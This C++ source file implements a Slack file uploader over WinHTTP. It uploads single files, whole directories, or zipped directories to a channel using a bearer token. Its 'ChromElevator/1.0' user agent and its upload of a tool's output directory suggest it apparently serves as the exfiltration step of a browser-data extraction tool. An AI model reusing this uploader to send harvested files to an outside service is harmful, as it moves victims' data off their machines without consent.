// (c) mrpotatoheado
// Licensed under the MIT License. See LICENSE file in the project root for full license information.

#include "slack_uploader.hpp"
#include "zip_writer.hpp"
#include <winhttp.h>
#include <fstream>
#include <sstream>
#include <vector>

#pragma comment(lib, "winhttp.lib")

namespace Slack {

    namespace {

        constexpr wchar_t kSlackHost[] = L"slack.com";
        constexpr wchar_t kApiPrefix[] = L"/api/";

        std::string ReadFileBytes(const std::filesystem::path& file) {
            std::ifstream in(file, std::ios::binary);
            if (!in) return {};
            std::ostringstream ss;
            ss << in.rdbuf();
            return ss.str();
        }

        std::string UrlEncode(const std::string& value) {
            static const char* hex = "0123456789ABCDEF";
            std::string out;
            out.reserve(value.size() * 3);
            for (unsigned char c : value) {
                if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
                    (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.' || c == '~') {
                    out += static_cast<char>(c);
                } else {
                    out += '%';
                    out += hex[c >> 4];
                    out += hex[c & 0x0F];
                }
            }
            return out;
        }

        std::string JsonEscape(const std::string& value) {
            std::string out;
            out.reserve(value.size() + 8);
            for (char c : value) {
                switch (c) {
                    case '"': out += "\\\""; break;
                    case '\\': out += "\\\\"; break;
                    case '\n': out += "\\n"; break;
                    case '\r': out += "\\r"; break;
                    case '\t': out += "\\t"; break;
                    default:
                        if (static_cast<unsigned char>(c) < 0x20) {
                            char buf[7];
                            sprintf_s(buf, "\\u%04X", static_cast<unsigned char>(c));
                            out += buf;
                        } else {
                            out += c;
                        }
                }
            }
            return out;
        }

        // Minimal JSON string lookup - sufficient for Slack's flat API responses.
        std::string JsonGetString(const std::string& json, const std::string& key) {
            const std::string needle = "\"" + key + "\"";
            size_t pos = json.find(needle);
            if (pos == std::string::npos) return {};
            pos = json.find(':', pos + needle.size());
            if (pos == std::string::npos) return {};
            pos = json.find('"', pos + 1);
            if (pos == std::string::npos) return {};

            std::string out;
            for (size_t i = pos + 1; i < json.size(); ++i) {
                char c = json[i];
                if (c == '\\' && i + 1 < json.size()) {
                    char next = json[++i];
                    if (next == 'n') out += '\n';
                    else if (next == 'r') out += '\r';
                    else if (next == 't') out += '\t';
                    else if (next == 'u' && i + 4 < json.size()) {
                        out += '?';
                        i += 4;
                    } else out += next;
                } else if (c == '"') {
                    break;
                } else {
                    out += c;
                }
            }
            return out;
        }

        bool JsonGetBool(const std::string& json, const std::string& key) {
            const std::string needle = "\"" + key + "\"";
            size_t pos = json.find(needle);
            if (pos == std::string::npos) return false;
            pos = json.find(':', pos + needle.size());
            if (pos == std::string::npos) return false;
            return json.compare(pos + 1, 4, "true") == 0;
        }

        struct UrlParts {
            std::wstring host;
            std::wstring path;
            bool secure = true;
        };

        bool ParseUrl(const std::string& url, UrlParts& parts) {
            std::string rest = url;
            parts.secure = true;

            if (rest.rfind("https://", 0) == 0) {
                rest = rest.substr(8);
            } else if (rest.rfind("http://", 0) == 0) {
                rest = rest.substr(7);
                parts.secure = false;
            } else {
                return false;
            }

            size_t slash = rest.find('/');
            std::string host = (slash == std::string::npos) ? rest : rest.substr(0, slash);
            std::string path = (slash == std::string::npos) ? "/" : rest.substr(slash);
            if (host.empty()) return false;

            parts.host = Core::ToWide(host);
            parts.path = Core::ToWide(path);
            return true;
        }

        struct HttpResponse {
            bool ok = false;
            std::string body;
            std::string error;
        };

        HttpResponse HttpPost(const std::wstring& host,
                              const std::wstring& path,
                              const std::wstring& extraHeaders,
                              const std::string& body,
                              bool secure) {
            HttpResponse result;

            HINTERNET session = WinHttpOpen(L"ChromElevator/1.0",
                                            WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                            WINHTTP_NO_PROXY_NAME,
                                            WINHTTP_NO_PROXY_BYPASS, 0);
            if (!session) {
                result.error = "WinHttpOpen failed";
                return result;
            }

            HINTERNET connect = WinHttpConnect(session, host.c_str(),
                                               secure ? INTERNET_DEFAULT_HTTPS_PORT : INTERNET_DEFAULT_HTTP_PORT, 0);
            if (!connect) {
                WinHttpCloseHandle(session);
                result.error = "WinHttpConnect failed";
                return result;
            }

            HINTERNET request = WinHttpOpenRequest(connect, L"POST", path.c_str(), nullptr,
                                                   WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
                                                   secure ? WINHTTP_FLAG_SECURE : 0);
            if (!request) {
                WinHttpCloseHandle(connect);
                WinHttpCloseHandle(session);
                result.error = "WinHttpOpenRequest failed";
                return result;
            }

            if (!extraHeaders.empty()) {
                WinHttpAddRequestHeaders(request, extraHeaders.c_str(),
                                         static_cast<DWORD>(-1), WINHTTP_ADDREQ_FLAG_ADD);
            }

            BOOL sent = WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                           const_cast<char*>(body.data()),
                                           static_cast<DWORD>(body.size()),
                                           static_cast<DWORD>(body.size()), 0);
            if (!sent || !WinHttpReceiveResponse(request, nullptr)) {
                result.error = "HTTP request failed (error " + std::to_string(GetLastError()) + ")";
                WinHttpCloseHandle(request);
                WinHttpCloseHandle(connect);
                WinHttpCloseHandle(session);
                return result;
            }

            DWORD statusCode = 0;
            DWORD statusSize = sizeof(statusCode);
            WinHttpQueryHeaders(request, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                WINHTTP_HEADER_NAME_BY_INDEX, &statusCode, &statusSize,
                                WINHTTP_NO_HEADER_INDEX);

            DWORD available = 0;
            do {
                available = 0;
                if (!WinHttpQueryDataAvailable(request, &available)) break;
                if (available == 0) break;

                std::string chunk(available, '\0');
                DWORD read = 0;
                if (!WinHttpReadData(request, &chunk[0], available, &read)) break;
                chunk.resize(read);
                result.body += chunk;
            } while (available > 0);

            result.ok = (statusCode >= 200 && statusCode < 300);

            WinHttpCloseHandle(request);
            WinHttpCloseHandle(connect);
            WinHttpCloseHandle(session);
            return result;
        }

        std::wstring AuthHeader(const std::string& token) {
            return L"Authorization: Bearer " + Core::ToWide(token) + L"\r\n";
        }

    }

    SlackUploader::SlackUploader(std::string token, std::string channelId)
        : m_token(std::move(token)), m_channelId(std::move(channelId)) {}

    UploadResult SlackUploader::UploadFile(const std::filesystem::path& file,
                                           const std::string& title,
                                           const std::string& comment) {
        const std::string data = ReadFileBytes(file);
        if (data.empty()) {
            UploadResult result;
            result.error = "File is empty or unreadable: " + file.string();
            return result;
        }

        return UploadBuffer(data, file.filename().string(), title, comment);
    }

    UploadResult SlackUploader::UploadBuffer(const std::string& data,
                                             const std::string& filename,
                                             const std::string& title,
                                             const std::string& comment) {
        UploadResult result;

        if (!IsConfigured()) {
            result.error = "Slack token or channel ID missing";
            return result;
        }

        if (data.empty()) {
            result.error = "Nothing to upload";
            return result;
        }

        // Step 1: request an upload URL
        const std::string formBody =
            "filename=" + UrlEncode(filename) + "&length=" + std::to_string(data.size());

        auto urlResponse = HttpPost(kSlackHost,
                                    std::wstring(kApiPrefix) + L"files.getUploadURLExternal",
                                    AuthHeader(m_token) +
                                        L"Content-Type: application/x-www-form-urlencoded\r\n",
                                    formBody, true);

        if (!urlResponse.ok || !JsonGetBool(urlResponse.body, "ok")) {
            result.error = "files.getUploadURLExternal failed: " +
                           JsonGetString(urlResponse.body, "error") +
                           (urlResponse.error.empty() ? "" : " (" + urlResponse.error + ")");
            return result;
        }

        const std::string uploadUrl = JsonGetString(urlResponse.body, "upload_url");
        const std::string fileId = JsonGetString(urlResponse.body, "file_id");
        if (uploadUrl.empty() || fileId.empty()) {
            result.error = "Slack returned no upload URL";
            return result;
        }

        // Step 2: push the bytes to the returned URL
        UrlParts parts;
        if (!ParseUrl(uploadUrl, parts)) {
            result.error = "Could not parse upload URL";
            return result;
        }

        auto uploadResponse = HttpPost(parts.host, parts.path,
                                       L"Content-Type: application/octet-stream\r\n",
                                       data, parts.secure);
        if (!uploadResponse.ok) {
            result.error = "Upload to Slack storage failed" +
                           (uploadResponse.error.empty() ? "" : " (" + uploadResponse.error + ")");
            return result;
        }

        // Step 3: complete the upload and share it into the channel
        std::string json = "{\"files\":[{\"id\":\"" + JsonEscape(fileId) + "\",\"title\":\"" +
                           JsonEscape(title.empty() ? filename : title) + "\"}],\"channel_id\":\"" +
                           JsonEscape(m_channelId) + "\"";
        if (!comment.empty()) {
            json += ",\"initial_comment\":\"" + JsonEscape(comment) + "\"";
        }
        json += "}";

        auto completeResponse = HttpPost(kSlackHost,
                                         std::wstring(kApiPrefix) + L"files.completeUploadExternal",
                                         AuthHeader(m_token) +
                                             L"Content-Type: application/json; charset=utf-8\r\n",
                                         json, true);

        if (!completeResponse.ok || !JsonGetBool(completeResponse.body, "ok")) {
            result.error = "files.completeUploadExternal failed: " +
                           JsonGetString(completeResponse.body, "error") +
                           (completeResponse.error.empty() ? "" : " (" + completeResponse.error + ")");
            return result;
        }

        result.ok = true;
        result.fileId = fileId;
        return result;
    }

    int SlackUploader::UploadDirectory(const std::filesystem::path& dir,
                                       const std::string& comment,
                                       const Core::Console& console) {
        if (!IsConfigured()) {
            console.Warn("Slack upload skipped: token or channel ID not provided");
            return 0;
        }

        if (!std::filesystem::exists(dir)) {
            console.Warn("Slack upload skipped: output directory does not exist");
            return 0;
        }

        int uploaded = 0;
        for (const auto& entry : std::filesystem::recursive_directory_iterator(dir)) {
            if (!entry.is_regular_file()) continue;

            auto res = UploadFile(entry.path(), entry.path().filename().string(), comment);
            if (res.ok) {
                uploaded++;
                console.Debug("  [+] Uploaded to Slack: " + entry.path().filename().string());
            } else {
                console.Warn("Slack upload failed for " + entry.path().filename().string() + ": " + res.error);
            }
        }

        return uploaded;
    }

    bool SlackUploader::UploadDirectoryAsZip(const std::filesystem::path& dir,
                                             const std::string& archiveName,
                                             const std::string& comment,
                                             const Core::Console& console) {
        if (!IsConfigured()) {
            console.Warn("Slack upload skipped: token or channel ID not provided");
            return false;
        }

        if (!std::filesystem::exists(dir)) {
            console.Warn("Slack upload skipped: output directory does not exist");
            return false;
        }

        ZipWriter zip;
        if (!zip.AddDirectory(dir, dir.filename().string())) {
            console.Warn("Slack upload skipped: no files to archive");
            return false;
        }

        std::string archive;
        if (!zip.Save(archive)) {
            console.Warn("Slack upload skipped: failed to build ZIP archive");
            return false;
        }

        console.Debug("  [+] Packed " + std::to_string(zip.FileCount()) + " file(s) into " +
                      archiveName + " (" + std::to_string(archive.size() / 1024) + " KB)");

        auto res = UploadBuffer(archive, archiveName, archiveName, comment);
        if (!res.ok) {
            console.Warn("Slack upload failed: " + res.error);
            return false;
        }

        return true;
    }

}
